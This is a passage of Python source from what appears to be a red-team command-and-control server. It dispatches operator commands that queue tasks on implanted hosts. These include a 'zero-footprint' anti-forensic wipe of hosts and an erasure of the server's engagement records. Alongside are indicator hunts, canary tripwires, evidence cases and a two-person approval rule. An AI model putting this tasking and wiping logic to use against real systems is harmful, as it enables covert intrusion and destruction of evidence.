            data = {"frozen": True, "by": operator, "since": moment["since"]}
            if moment["note"]:
                data["note"] = moment["note"]
            if moment["until"]:
                data["until"] = moment["until"]
                data["seconds"] = seconds
            self.emit("engagement.frozen", data=dict(data))
            return ok(data)

        if cmd == "engagement.state":
            with self._lock:
                moment = dict(self.frozen) if self.frozen else None
                refused = self.freeze_refused
                last_cmd = self.freeze_last
                thawed_by = self.freeze_thawed_by
                holds = len(self.holds)
            out: Dict[str, Any] = {"frozen": moment is not None,
                                   "refused": int(refused), "holds": holds}
            if moment is not None:
                out.update({"by": moment["by"], "since": moment["since"]})
                if moment.get("until"):
                    out["until"] = moment["until"]
                    out["left_sec"] = int(moment["until"] - _now())
                if moment.get("note"):
                    out["note"] = moment["note"]
                out["refused_last"] = last_cmd
            if thawed_by:
                out["thawed_by"] = thawed_by
            return ok(out)

        if cmd == "fleet.compare":
            a_id = str(args.get("a", "") or "").strip()
            b_id = str(args.get("b", "") or "").strip()
            if not a_id or not b_id:
                return fail("fleet.compare needs two agents: a and b")
            if a_id == b_id:
                return fail("fleet.compare needs two different agents")
            with self._lock:
                a = dict(self.agents.get(a_id) or {})
                b = dict(self.agents.get(b_id) or {})
            if not a:
                return fail(f"fleet.compare: there is no agent called {a_id!r}")
            if not b:
                return fail(f"fleet.compare: there is no agent called {b_id!r}")
            fields = ("host", "os", "arch", "user", "transport", "version",
                      "state", "sleep", "jitter")
            rows = []
            same = 0
            for field in fields:
                left = str(a.get(field, "") or "")
                right = str(b.get(field, "") or "")
                equal = left == right
                if equal:
                    same += 1
                rows.append({"field": field, "a": left, "b": right, "same": equal})
            for field in ("caps", "tags"):
                left = ",".join(str(x) for x in (a.get(field) or []))
                right = ",".join(str(x) for x in (b.get(field) or []))
                equal = left == right
                if equal:
                    same += 1
                rows.append({"field": field, "a": left, "b": right, "same": equal})
            a_tags = [str(t) for t in (a.get("tags") or [])]
            b_tags = [str(t) for t in (b.get("tags") or [])]
            b_low = {t.lower() for t in b_tags}
            a_low = {t.lower() for t in a_tags}
            now = _now()
            return ok({
                "a": {"id": a_id, "host": a.get("host", ""),
                      "state": a.get("state", ""),
                      "quiet_sec": int(now - float(a.get("last_seen", now)))},
                "b": {"id": b_id, "host": b.get("host", ""),
                      "state": b.get("state", ""),
                      "quiet_sec": int(now - float(b.get("last_seen", now)))},
                "rows": rows,
                "same": same,
                "differ": len(rows) - same,
                "shared_tags": sorted(t for t in a_tags if t.lower() in b_low),
                "only_a": sorted(t for t in a_tags if t.lower() not in b_low),
                "only_b": sorted(t for t in b_tags if t.lower() not in a_low),
            })

        if cmd == "server.queue":
            with self._lock:
                dead = [{"task_id": t["id"], "agent_id": t["agent_id"],
                         "kind": t["kind"], "attempts": int(t.get("attempts", 0) or 0),
                         "err": t.get("err", ""), "trace_id": t.get("trace_id", "")}
                        for t in self.tasks.values() if t.get("state") == "dead"]
            with self._lock:
                counts = {"queued": 0, "delivered": 0, "done": 0, "failed": 0,
                          "dead": 0}
                for task in self.tasks.values():
                    state = str(task.get("state", ""))
                    if state in counts:
                        counts[state] += 1
                breakers = sum(1 for value in self.breakers.values()
                               if value >= BREAKER_THRESHOLD)
            return ok({
                "pending": counts["queued"] + counts["delivered"],
                "done": counts["done"],
                "failed": counts["failed"],
                "dead": counts["dead"],
                "quiet": bool(self.quiet),
                "breakers_open": breakers,
                "max_in_flight_per_agent": 4,
                "max_deliver_per_minute_per_agent": 60,
                "max_deliver_per_second": 200,
                "max_attempts": MAX_ATTEMPTS,
                "breaker_threshold": BREAKER_THRESHOLD,
                "breaker_cooldown_s": 60,
                "dead_letter": dead,
                "dead_letter_count": len(dead),
            })

        if cmd == "task.priority":
            task_id = str(args.get("task_id", "") or "")
            try:
                priority = int(args.get("priority", 0) or 0)
            except (TypeError, ValueError):
                return fail("task.priority needs a numeric priority")
            with self._lock:
                task = self.tasks.get(task_id)
                if task is None:
                    return fail(f"there is no task called {task_id!r}")
                task["priority"] = priority
            return ok({"task_id": task_id, "priority": priority})

        if cmd == "workflow.list":
            with self._lock:
                workflows = [dict(w) for w in self.workflows.values()]
                runs = [dict(r) for r in
                        sorted(self.workflow_runs.values(),
                               key=lambda r: r.get("started", ""), reverse=True)][:20]
            return ok({"workflows": workflows, "count": len(workflows), "runs": runs})

        if cmd == "workflow.add":
            name = str(args.get("name", "") or "").strip()
            if not name:
                return fail("workflow.add needs a name")
            steps = args.get("steps") or []
            if not isinstance(steps, list) or not steps:
                return fail("workflow.add needs at least one step")
            for step in steps:
                if not isinstance(step, dict) or not step.get("kind"):
                    return fail("workflow.add: a step needs a kind")
            params = args.get("params") or []
            if isinstance(params, str):
                params = [p.strip() for p in params.split(",") if p.strip()]
            workflow = {
                "name": name,
                "description": str(args.get("description", "") or ""),
                "params": list(params),
                "steps": steps,
                "created_by": operator,
                "created": _now(),
                "runs": 0,
            }
            with self._lock:
                self.workflows[name] = workflow
            self.emit("workflow.created", data={"workflow": name,
                                                "steps": len(steps)},
                      sender=operator)
            return ok({"workflow": workflow})

        if cmd == "workflow.remove":
            name = str(args.get("name", "") or "").strip()
            with self._lock:
                if name not in self.workflows:
                    return fail(f"workflow.remove: there is no workflow called {name!r}")
                self.workflows.pop(name, None)
            self.emit("workflow.removed", data={"workflow": name}, sender=operator)
            return ok({"removed": name})

        if cmd == "workflow.run":
            name = str(args.get("name", "") or "").strip()
            with self._lock:
                workflow = self.workflows.get(name)
            if workflow is None:
                return fail(f"workflow.run: there is no workflow called {name!r}")
            params = args.get("params") or {}
            if not isinstance(params, dict):
                params = {}
            params = {str(k): str(v) for k, v in params.items()}
            missing = [p for p in workflow.get("params", [])
                       if not str(params.get(p, "")).strip()]
            if missing:
                return fail("workflow.run: the workflow needs parameters: "
                            + ", ".join(missing))
            with self._lock:
                self._workflow_seq += 1
                run_id = f"wfrun{self._workflow_seq:04d}"
            run = {
                "id": run_id,
                "workflow": name,
                "state": "queued",
                "params": params,
                "started": _now(),
                "by": operator,
                "steps": [],
                "current": 0,
            }
            with self._lock:
                self.workflow_runs[run_id] = run
            self.emit("workflow.started", data={"workflow": name, "run": run_id},
                      sender=operator)
            thread = threading.Thread(target=self._run_workflow,
                                      args=(run_id, workflow, params), daemon=True)
            thread.start()
            self._threads.append(thread)
            return ok({"run_id": run_id, "run": dict(run)})

        if cmd == "workflow.status":
            run_id = str(args.get("run_id", "") or "").strip()
            with self._lock:
                run = self.workflow_runs.get(run_id)
            if run is None:
                return fail(f"workflow.status: there is no run called {run_id!r}")
            return ok({"run": dict(run)})

        if cmd == "task.chain":
            agent_id = str(args.get("id", "") or "")
            stages = args.get("stages") or []
            if not isinstance(stages, list) or not stages:
                return fail("task.chain: a chain needs at least one stage")
            first = stages[0]
            problem = self._refusal(agent_id, str(first.get("kind", "")))
            if problem:
                return fail(problem)
            with self._lock:
                if agent_id not in self.agents:
                    return fail(f"unknown agent {agent_id!r}")
                chain_id = new_id("chain")
                self.chains[chain_id] = {
                    "id": chain_id,
                    "agent_id": agent_id,
                    "stages": [dict(stage) for stage in stages],
                    "stage": 0,
                }
            task = self._queue_task(agent_id, str(first.get("kind", "")),
                                    first.get("args") or {})
            with self._lock:
                task["chain_id"] = chain_id
                task["stage"] = 0
            self.emit("chain.started", agent_id, task_id=task["id"],
                      data={"chain": chain_id, "stages": len(stages)})
            return ok({"chain_id": chain_id, "task_id": task["id"],
                       "agent_id": agent_id, "stages": len(stages),
                       "state": task["state"]})

        if cmd == "alerts.list":
            rules = self.alerts
            return ok({"alerts": rules, "count": len(rules)})

        if cmd == "alerts.set":
            cleaned = []
            for r in args.get("rules") or []:
                if not isinstance(r, dict):
                    continue
                cleaned.append({
                    "name": str(r.get("name", "") or ""),
                    "event": str(r.get("event", "") or ""),
                    "tag": str(r.get("tag", "") or ""),
                    "agent": str(r.get("agent", "") or ""),
                    "task_kind": str(r.get("task_kind", "") or ""),
                    "cooldown_s": int(r.get("cooldown_s", 0) or 0),
                    "webhook": str(r.get("webhook", "") or ""),
                })
            with self._lock:
                self.alerts = cleaned
            return ok({"alerts": cleaned, "count": len(cleaned)})

        if cmd in ("task.claim", "task.release"):
            task_id = str(args.get("task_id", ""))
            with self._lock:
                task = self.tasks.get(task_id)
                if task is None:
                    return fail(f"{cmd}: no such task")
                holder = str(task.get("claimed_by", ""))
                if cmd == "task.claim":
                    if task.get("state") in ("done", "failed", "cancelled"):
                        return fail(f"task.claim: task {task_id} is already {task['state']}")
                    if holder and holder != operator:
                        return fail(f"task.claim: task {task_id} is claimed by {holder}")
                    if not holder:
                        task["claimed_by"] = operator
                        task["claimed_at"] = _now()
                else:
                    if holder and holder != operator:
                        return fail(f"task.release: task {task_id} is claimed by {holder}")
                    task.pop("claimed_by", None)
                    task.pop("claimed_at", None)
                snapshot = dict(task)
            kind = "task.claimed" if cmd == "task.claim" else "task.released"
            self.emit(kind, snapshot["agent_id"], task_id=task_id, data={"by": operator})
            return ok(
                {
                    "task_id": task_id,
                    "agent_id": snapshot["agent_id"],
                    "claimed_by": snapshot.get("claimed_by", ""),
                    "state": snapshot.get("state", ""),
                }
            )

        if cmd == "operators.focus":
            agent_id = str(args.get("id", ""))
            with self._lock:
                if agent_id and agent_id not in self.agents:
                    return fail(f"operators.focus: unknown agent {agent_id!r}")
                presence = self.op_sessions.get(operator)
                if presence is None:
                    return fail(f"operators.focus: {operator!r} is not connected")
                previous = presence.get("focus", "")
                presence["focus"] = agent_id
                presence["focus_at"] = _now() if agent_id else ""
            self.emit(
                "operator.focus",
                data={"operator": operator, "agent_id": agent_id},
                sender=operator,
            )
            return ok({"operator": operator, "agent_id": agent_id, "previous": previous})

        if cmd == "task.cancel":
            task_id = str(args.get("task_id", ""))
            with self._lock:
                task = self.tasks.get(task_id)
                if task is None:
                    return fail("unknown task")
                # Same rule as the Go server: a finished or already cancelled
                # task cannot be cancelled again.
                if task["state"] in ("done", "failed", "cancelled"):
                    return fail(f"task {task_id!r} cannot be cancelled")
                previous = task["state"]
                task["state"] = "cancelled"
                agent_id = task["agent_id"]
                if previous == "delivered":
                    queue = self.pending_cancels.setdefault(agent_id, [])
                    if len(queue) < 4:
                        queue.append(task_id)
            self.emit("task.cancelled", agent_id, task_id=task_id, data={"was": previous})
            return ok({"task_id": task_id, "state": "cancelled"})

        if cmd == "engagement.wipe":
            # The end of an engagement: the record of the machines that
            # were touched stops existing on the server.
            with self._lock:
                agents = len(self.agents)
                tasks = len(self.tasks)
                schedules = len(self.schedules)
                self.agents.clear()
                self.tasks.clear()
                self.schedules.clear()
                self.open_sessions.clear()
            self.emit("engagement.wiped", data={"agents": agents, "tasks": tasks,
                                                "schedules": schedules})
            return ok({"agents": agents, "tasks": tasks, "schedules": schedules})

        if cmd in ("forensics.survey", "forensics.report", "forensics.verify",
                   "forensics.timeline", "forensics.wipe", "forensics.self",
                   "forensics.decommission", "forensics.deadman"):
            # The zero-footprint wipe of a host.
            #
            # The command does not touch the host itself: it queues the
            # task that does, and the answer of the implant carries what
            # was removed and what the platform refused to let it
            # remove.  The command names one host or a group of them.
            kind = _forensic_task_kind(cmd)
            task_args = {}
            for key in ("what", "dry_run", "journal", "minutes"):
                if key in args and args[key] is not None:
                    task_args[key] = args[key]
            agent_id = str(args.get("id", "") or "")
            if agent_id:
                problem = self._refusal(agent_id, kind)
                if problem:
                    return fail(problem)
                task = self._queue_task(agent_id, kind, task_args)
                return ok({"task_id": task["id"], "agent_id": agent_id,
                           "kind": kind})
            targets = _select_agents(self.agents, args)
            if not targets:
                return fail("no agents matched")
            rows = []
            for target in targets:
                target_id = str(target.get("id", ""))
                problem = self._refusal(target_id, kind)
                if problem:
                    rows.append({"agent_id": target_id, "error": problem})
                    continue
                task = self._queue_task(target_id, kind, task_args)
                rows.append({"agent_id": target_id, "task_id": task["id"],
                             "state": task["state"]})
            return ok({"tasks": rows, "count": len(rows), "kind": kind})

        # ---- the hunt: the indicators of the team ------------------------
        if cmd == "hunt.add":
            # An indicator goes into the catalogue of the team.  The
            # catalogue is shared, so the value is checked against the
            # ones that are already there.
            with self._lock:
                kind = str(args.get("kind", "") or "").strip().lower()
                value = str(args.get("value", "") or "").strip()
                if not value:
                    return fail("hunt.add: an indicator needs a value")
                if not kind:
                    kind = "hash" if _looks_like_hash(value) else ""
                if kind not in HUNT_KINDS:
                    return fail(f"hunt.add: unknown kind of indicator {kind!r}")
                for existing in self.hunt_indicators.values():
                    if existing["kind"] == kind and existing["value"] == value:
                        return fail("hunt.add: the indicator is already in the catalogue")
                self._hunt_seq += 1
                entry = {
                    "id": f"i-{self._hunt_seq:04x}",
                    "kind": kind,
                    "value": value,
                    "label": str(args.get("label", "") or "").strip(),
                    "note": str(args.get("note", "") or "").strip(),
                    "source": str(args.get("source", "") or "").strip(),
                    "added": _now(),
                    "hits": 0,
                }
                self.hunt_indicators[entry["id"]] = entry
            return ok(dict(entry))

        if cmd == "hunt.list":
            # The catalogue, or the part of it the operator is looking
            # for.  The search is over the value, the label, the note and
            # the source: the operator remembers the ticket and not the
            # hash.
            query = str(args.get("query", "") or "").strip().lower()
            kind = str(args.get("kind", "") or "").strip().lower()
            with self._lock:
                rows = []
                for entry in self.hunt_indicators.values():
                    if kind and entry["kind"] != kind:
                        continue
                    if query:
                        hay = " ".join([
                            entry["value"], entry["label"], entry["note"],
                            entry["source"],
                        ]).lower()
                        if query not in hay:
                            continue
                    rows.append(dict(entry))
                rows.sort(key=lambda row: row["id"])
                total = len(self.hunt_indicators)
            return ok({"indicators": rows, "count": len(rows), "total": total})

        if cmd == "hunt.remove":
            indicator_id = str(args.get("id", "") or "").strip()
            with self._lock:
                if indicator_id not in self.hunt_indicators:
                    return fail(f"hunt.remove: no such indicator {indicator_id!r}")
                del self.hunt_indicators[indicator_id]
            return ok({"id": indicator_id, "removed": True})

        if cmd == "hunt.sweep":
            # The hunt itself: the catalogue goes to one host, or to
            # every host a filter selects.  The implant is told what to
            # look for and not what else the team knows.
            with self._lock:
                items = [dict(entry) for entry in self.hunt_indicators.values()]
            given = args.get("indicators") or []
            if isinstance(given, list) and given:
                # The indicators of the moment are not written into the
                # catalogue: the catalogue is what the team shares.
                items = []
                for entry in given:
                    if not isinstance(entry, dict):
                        continue
                    value = str(entry.get("value", "") or "").strip()
                    if not value:
                        continue
                    items.append({
                        "id": str(entry.get("id", "") or ""),
                        "kind": str(entry.get("kind", "") or "").strip().lower(),
                        "value": value,
                        "label": str(entry.get("label", "") or ""),
                    })
            if not items:
                return fail("hunt.sweep: the catalogue is empty")
            task_args: Dict[str, Any] = {"indicators": items}
            roots = args.get("roots") or []
            if isinstance(roots, list) and roots:
                task_args["roots"] = [str(r) for r in roots if str(r).strip()]
            agent_id = str(args.get("id", "") or "").strip()
            if agent_id:
                task = self._queue_task(agent_id, "hunt.scan", task_args)
                return ok({"task_id": task["id"], "agent_id": agent_id,
                           "kind": "hunt.scan", "indicators": len(items)})
            targets = _select_agents(self.agents, args)
            if not targets:
                return fail("hunt.sweep: no agents matched")
            rows = []
            for target in targets:
                target_id = str(target.get("id", ""))
                task = self._queue_task(target_id, "hunt.scan", task_args)
                rows.append({"agent_id": target_id, "task_id": task["id"],
                             "state": task["state"]})
            return ok({"tasks": rows, "count": len(rows), "kind": "hunt.scan",
                       "indicators": len(items)})

        # ---- the health of the fleet -------------------------------------
        if cmd == "health.fleet":
            # The score of every host, worst first.  The parts of the
            # score travel with it: a number an operator cannot explain
            # is a number nobody acts on.
            with self._lock:
                agents = [dict(a) for a in self.agents.values()]
                tasks = [dict(t) for t in self.tasks.values()]
            reports = _score_fleet(agents, tasks)
            counts: Dict[str, int] = {}
            for report in reports:
                counts[report["grade"]] = counts.get(report["grade"], 0) + 1
            average = 0
            if reports:
                average = sum(int(r["score"]) for r in reports) // len(reports)
            return ok({"reports": reports, "count": len(reports),
                       "average": average, "counts": counts, "at": _now()})

        # ---- the evidence files -------------------------------------------
        if cmd == "case.create":
            # A case is opened by somebody, at a time: the chain of
            # custody starts with that and cannot be written afterwards.
            title = str(args.get("title", "") or "").strip()
            if not title:
                return fail("case.create: a case needs a title")
            with self._lock:
                self._case_seq += 1
                case_id = f"c-{self._case_seq:04d}"
                case = {
                    "id": case_id,
                    "title": title,
                    "notes": str(args.get("notes", "") or "").strip(),
                    "operator": operator,
                    "state": "open",
                    "opened": _now(),
                    "closed": 0,
                    "artefacts": [],
                    "events": [],
                    "head": "",
                }
                _case_append_event(case, operator, "opened", "",
                                   "the case was opened")
                self.cases[case_id] = case
            return ok({"id": case_id, "title": title, "state": "open",
                       "operator": operator, "opened": case["opened"],
                       "head": case["head"]})

        if cmd == "case.list":
            with self._lock:
                rows = []
                for case in self.cases.values():
                    row = {
                        "id": case["id"],
                        "title": case["title"],
                        "state": case["state"],
                        "operator": case["operator"],
                        "opened": case["opened"],
                        "closed": case["closed"],
                        "artefacts": len(case["artefacts"]),
                        "events": len(case["events"]),
                        "head": case["head"],
                        "intact": _case_verify(case)[0],
                    }
                    rows.append(row)
                rows.sort(key=lambda row: row["id"], reverse=True)
            return ok({"cases": rows, "count": len(rows)})

        if cmd == "case.get":
            # One case with its chain of custody.  The verification is
            # part of the answer: a chain that does not fit is shown as
            # broken, and the event where it breaks is named.
            case_id = str(args.get("id", "") or "").strip()
            with self._lock:
                case = self.cases.get(case_id)
                if case is None:
                    return fail(f"case.get: no such case {case_id!r}")
                payload = {
                    "id": case["id"],
                    "title": case["title"],
                    "notes": case["notes"],
                    "state": case["state"],
                    "operator": case["operator"],
                    "opened": case["opened"],
                    "closed": case["closed"],
                    "artefacts": [dict(a) for a in case["artefacts"]],
                    "events": [dict(e) for e in case["events"]],
                    "head": case["head"],
                }
            intact, broken_at, reason = _case_verify(payload)
            payload["intact"] = intact
            payload["broken_at"] = broken_at
            payload["reason"] = reason
            return ok(payload)

        if cmd == "case.add":
            # A piece of evidence enters the case.  The hash travels
            # with it: it is what proves that the bytes did not change
            # since they were taken.
            case_id = str(args.get("id", "") or "").strip()
            ref = str(args.get("ref", "") or "").strip()
            if not ref:
                return fail("case.add: an artefact needs a reference")
            with self._lock:
                case = self.cases.get(case_id)
                if case is None:
                    return fail(f"case.add: no such case {case_id!r}")
                if case["state"] != "open":
                    return fail("case.add: the case is closed")
                artefact = {
                    "id": f"{case_id}-a{len(case['artefacts']) + 1:03d}",
                    "kind": str(args.get("kind", "") or "evidence").strip(),
                    "ref": ref,
                    "sha256": str(args.get("sha256", "") or "").strip().lower(),
                    "size": int(args.get("size", 0) or 0),
                    "agent_id": str(args.get("agent_id", "") or "").strip(),
                    "task_id": str(args.get("task_id", "") or "").strip(),
                    "taken": _now(),
                    "taken_by": operator,
                    "note": str(args.get("note", "") or "").strip(),
                }
                case["artefacts"].append(artefact)
                _case_append_event(case, operator, "added", artefact["id"],
                                   f"{artefact['kind']} {artefact['ref']}")
            return ok(dict(artefact))

        if cmd == "case.close":
            # The case is closed.  The last event of the chain says who
            # closed it and when, and the chain cannot be reopened.
            case_id = str(args.get("id", "") or "").strip()
            with self._lock:
                case = self.cases.get(case_id)
                if case is None:
                    return fail(f"case.close: no such case {case_id!r}")
                if case["state"] != "open":
                    return fail("case.close: the case is closed")
                case["state"] = "closed"
                case["closed"] = _now()
                _case_append_event(case, operator, "closed", "",
                                   str(args.get("note", "") or "").strip())
                head = case["head"]
            return ok({"id": case_id, "state": "closed", "closed": case["closed"],
                       "head": head})

        # ---- the two-person rule -------------------------------------------
        if cmd == "approval.request":
            # An operation that waits for a second pair of eyes.  The
            # request is not a task: it is the promise that a task will
            # be queued once somebody else says yes.
            kind = str(args.get("kind", "") or "").strip()
            if not kind:
                return fail("approval.request: a request needs the kind of the "
                            "operation")
            agent_id = str(args.get("agent", "") or "").strip()
            reason = str(args.get("reason", "") or "").strip()
            task_args = args.get("args")
            if not isinstance(task_args, dict):
                task_args = {}
            with self._lock:
                self._approval_seq += 1
                request_id = f"a-{self._approval_seq:04d}"
                now = _now()
                request = {
                    "id": request_id,
                    "kind": kind,
                    "agent_id": agent_id,
                    "args": dict(task_args),
                    "reason": reason,
                    "requested_by": operator,
                    "requested_at": now,
                    "state": "pending",
                    "decided_by": "",
                    "decided_at": 0,
                    "note": "",
                    "expires_at": now + APPROVAL_TTL,
                }
                self.approvals[request_id] = request
                payload = dict(request)
            return ok(payload)

        if cmd == "approval.list":
            # The queue of the team: what waits, and what was decided.
            state = str(args.get("state", "") or "").strip()
            with self._lock:
                rows = []
                for request in self.approvals.values():
                    _approval_expire(request)
                    if state and request["state"] != state:
                        continue
                    rows.append(dict(request))
                rows.sort(key=lambda row: (row["requested_at"], row["id"]),
                          reverse=True)
            return ok({"requests": rows, "count": len(rows)})

        if cmd == "approval.get":
            request_id = str(args.get("id", "") or "").strip()
            with self._lock:
                request = self.approvals.get(request_id)
                if request is None:
                    return fail(f"approval.get: no such request {request_id!r}")
                _approval_expire(request)
                payload = dict(request)
            return ok(payload)

        if cmd in ("approval.approve", "approval.deny"):
            # The decision does the work: the approved operation is
            # queued on the host right away.  The operator who asked for
            # it cannot decide it -- that is the whole point of the rule.
            request_id = str(args.get("id", "") or "").strip()
            note = str(args.get("note", "") or "").strip()
            with self._lock:
                request = self.approvals.get(request_id)
                if request is None:
                    return fail(f"{cmd}: no such request {request_id!r}")
                _approval_expire(request)
                if request["state"] != "pending":
                    return fail(f"{cmd}: the request was already decided")
                if request["requested_by"] == operator:
                    return fail(f"{cmd}: the operator who asked for it cannot "
                                "decide it")
                request["state"] = "approved" if cmd == "approval.approve" else "denied"
                request["decided_by"] = operator
                request["decided_at"] = _now()
                request["note"] = note
                payload = dict(request)
            if payload["state"] == "approved" and payload["agent_id"] and payload["kind"]:
                task = self._queue_task(payload["agent_id"], payload["kind"],
                                        payload["args"])
                payload["task_id"] = task["id"]
            return ok(payload)

        # ---- the tripwires --------------------------------------------------
        if cmd == "canary.plant":
            # A tripwire is planted on a host: a small file with a secret
            # in it, in a place where nothing of the engagement belongs.
            # The token never travels to the console.
            agent_id = str(args.get("agent", "") or "").strip()
            label = str(args.get("label", "") or "").strip()
            note = str(args.get("note", "") or "").strip()
            if not agent_id:
                return fail("canary.plant: a canary needs the host it is "
                            "planted on")
            if not label:
                return fail("canary.plant: a canary needs a label")
            with self._lock:
                self._canary_seq += 1
                canary_id = f"c-{self._canary_seq:04d}"
                token = secrets.token_hex(32)
                entry = {
                    "id": canary_id,
                    "label": label,
                    "token": token,
                    "agent_id": agent_id,
                    "kind": "file",
                    "state": "planted",
                    "planted_at": _now(),
                    "checked_at": 0,
                    "note": note,
                    "verdict": "",
                }
                self.canaries[canary_id] = entry
                planted_at = entry["planted_at"]
            task = self._queue_task(agent_id, "canary.plant",
                                    {"id": canary_id, "token": token, "label": label})
            return ok({"id": canary_id, "label": label, "agent_id": agent_id,
                       "state": "planted", "task_id": task["id"],
                       "planted_at": planted_at})

        if cmd == "canary.list":
            agent_id = str(args.get("agent", "") or "").strip()
            with self._lock:
                rows = []
                for entry in self.canaries.values():
                    if agent_id and entry["agent_id"] != agent_id:
                        continue
                    row = dict(entry)
                    row.pop("token", None)
                    rows.append(row)
                rows.sort(key=lambda row: (row["planted_at"], row["id"]),
                          reverse=True)
            return ok({"canaries": rows, "count": len(rows)})

        if cmd == "canary.get":
            canary_id = str(args.get("id", "") or "").strip()
            with self._lock:
                entry = self.canaries.get(canary_id)
                if entry is None:
                    return fail(f"canary.get: no such canary {canary_id!r}")
                payload = dict(entry)
                payload.pop("token", None)
            return ok(payload)

        if cmd == "canary.check":
            # The look: every host that has tripwires is asked about them.
            agent_id = str(args.get("agent", "") or "").strip()
            with self._lock:
                if args.get("all"):
                    targets = [dict(a) for a in self.agents.values()]
                elif agent_id:
                    targets = [dict(a) for a in self.agents.values()
                               if str(a.get("id", "")) == agent_id]
                else:
                    targets = _select_agents(self.agents, args)
                wanted = []
                for target in targets:
                    items = [dict(c) for c in self.canaries.values()
                             if c["agent_id"] == target.get("id")]
                    if not items:
                        continue
                    wanted.append((str(target.get("id", "")), items))
            # The tasks are queued outside the lock: the queue takes the
            # lock of its own.
            rows = []
            for target_id, items in wanted:
                task = self._queue_task(
                    target_id, "canary.check",
                    {"canaries": [{"id": c["id"]} for c in items]})
                rows.append({"agent_id": target_id,
                             "task_id": task["id"],
                             "state": task["state"],
                             "canaries": len(items)})
            if not rows:
                return fail("canary.check: no agents matched")
            return ok({"tasks": rows, "count": len(rows), "asked": len(rows)})

        if cmd == "canary.remove":
            # The operator stops watching the tripwire.  The file on the
            # host stays where it is.
            canary_id = str(args.get("id", "") or "").strip()
            with self._lock:
                if canary_id not in self.canaries:
                    return fail(f"canary.remove: no such canary {canary_id!r}")
                del self.canaries[canary_id]
            return ok({"id": canary_id, "removed": True})

        # ---- the baseline of a host ------------------------------------------
        if cmd == "baseline.add":
            # The path of the baseline is named, the host is named, and
            # the rest of the entry says why it is watched.  The server
            # does not ask the file itself: the look is queued through
            # baseline.check.
            agent_id = str(args.get("agent", "") or "").strip()
            path = str(args.get("path", "") or "").strip()
            label = str(args.get("label", "") or "").strip()
            note = str(args.get("note", "") or "").strip()
            if not agent_id:
                return fail("baseline.add: the host of the path was not named")
            if not path:
                return fail("baseline.add: the path was not named")
            with self._lock:
                for entry in self.baseline.values():
                    if entry["agent_id"] == agent_id and entry["path"] == path:
                        return fail("baseline.add: the path is already watched "
                                    "on that host")
                self._baseline_seq += 1
                entry_id = f"b-{self._baseline_seq:04d}"
                self.baseline[entry_id] = {
                    "id": entry_id,
                    "agent_id": agent_id,
                    "path": path,
                    "label": label,
                    "note": note,
                    "added": _now(),
                    "added_by": operator,
                    "state": "unknown",
                    "sha256": "",
                    "size": 0,
                    "mtime": 0,
                    "seen": 0,
                    "changed": 0,
                    "changes": 0,
                    "last_note": "",
                }
            return ok({"id": entry_id, "agent_id": agent_id, "path": path,
                       "state": "unknown"})

        if cmd == "baseline.list":
            agent_id = str(args.get("agent", "") or "").strip()
            state = str(args.get("state", "") or "").strip()
            with self._lock:
                rows = [dict(e) for e in self.baseline.values()]
            if agent_id:
                rows = [row for row in rows if row["agent_id"] == agent_id]
            if state:
                rows = [row for row in rows if row["state"] == state]
            rows.sort(key=lambda row: (row["agent_id"], row["path"]))
            return ok({"entries": rows, "count": len(rows)})

        if cmd == "baseline.remove":
            # The operator stops watching the path; the file on the
            # host stays where it is.
            entry_id = str(args.get("id", "") or "").strip()
            with self._lock:
                if entry_id not in self.baseline:
                    return fail(f"baseline.remove: no such entry {entry_id!r}")
                del self.baseline[entry_id]
            return ok({"id": entry_id, "removed": True})

        if cmd == "baseline.check":
            # The look: the server asks the hosts about the paths that
            # are watched on them, and the answer of the implant says
            # what is there.  The findings travel in the metadata of the
            # answer as one short JSON string, so the ledger and the
            # answer the operator reads cannot disagree.
            agent_id = str(args.get("agent", "") or "").strip()
            if not agent_id:
                return fail("baseline.check: the host was not named")
            with self._lock:
                paths = sorted({e["path"] for e in self.baseline.values()
                                if e["agent_id"] == agent_id})
            if not paths:
                return fail("baseline.check: no paths are watched on that host")
            task = self._queue_task(agent_id, "baseline.look", {"paths": paths})
            return ok({"task_id": task["id"], "agent_id": agent_id,
                       "state": task["state"], "paths": len(paths)})

        # ---- the notes of the team about a host -------------------------------
        if cmd == "note.add":
            agent_id = str(args.get("agent", "") or "").strip()
            text = str(args.get("text", "") or "").strip()
            if not agent_id:
                return fail("note.add: the host was not named")
            if not text:
                return fail("note.add: the line was not written")
            with self._lock:
                self._note_seq += 1
                note_id = f"n-{self._note_seq:04d}"
                self.notes[note_id] = {
                    "id": note_id,
                    "agent_id": agent_id,
                    "text": text,
                    "author": operator,
                    "written": _now(),
                    "pinned": False,
                }
            return ok({"id": note_id, "agent_id": agent_id, "text": text,
                       "author": operator, "written": _now()})

        if cmd == "note.list":
            agent_id = str(args.get("agent", "") or "").strip()
            with self._lock:
                rows = [dict(n) for n in self.notes.values()]
            if agent_id:
                rows = [row for row in rows if row["agent_id"] == agent_id]
            rows.sort(key=lambda row: (not row.get("pinned", False),
                                        -int(row.get("written", 0))))
            return ok({"notes": rows, "count": len(rows)})

        if cmd == "note.show":
            note_id = str(args.get("id", "") or "").strip()
            with self._lock:
                row = self.notes.get(note_id)
                if row is None:
                    return fail(f"note.show: no such note {note_id!r}")
                return ok(dict(row))

        if cmd == "note.remove":
            # The operator stops watching the line; the host and the
            # dossier of the host stay as they are.
            note_id = str(args.get("id", "") or "").strip()
            with self._lock:
                if note_id not in self.notes:
                    return fail(f"note.remove: no such note {note_id!r}")
                del self.notes[note_id]
            return ok({"id": note_id, "removed": True})

        # ---- the wires to the outside world ------------------------------
        if cmd == "hook.add":
            url = str(args.get("url", "") or "").strip()
            if not url:
                return fail("hook.add: the URL was not written")
            if len(url) > 512:
                return fail("hook.add: the URL is not one the server posts to")
            parts = urlparse(url)
            if parts.scheme not in ("http", "https") or not parts.netloc:
                return fail("hook.add: the URL is not one the server posts to")
            kinds = []
            for pattern in _string_list(args.get("kinds")):
                body = pattern[:-1] if pattern.endswith("*") else pattern
                if (not body or len(pattern) > 64
                        or not all(ch.isalnum() or ch in "._-" for ch in body)):
                    return fail(f"hook.add: {pattern!r} is not a kind")
                if pattern not in kinds:
                    kinds.append(pattern)
            if len(kinds) > 32:
                return fail("hook.add: a wire carries at most 32 kinds")
            with self._lock:
                if len(self.hooks) >= 64:
                    return fail("hook.add: the team writes down too many wires")
                self._hook_seq += 1
                hook_id = f"h-{self._hook_seq:04d}"
                self.hooks[hook_id] = {
                    "id": hook_id,
                    "url": url,
                    "kinds": kinds,
                    "secret": str(args.get("secret", "") or ""),
                    "creator": operator,
                    "created": _now(),
                }
            return ok({"id": hook_id, "url": url, "kinds": kinds,
                       "creator": operator, "created": _now()})

        if cmd == "hook.list":
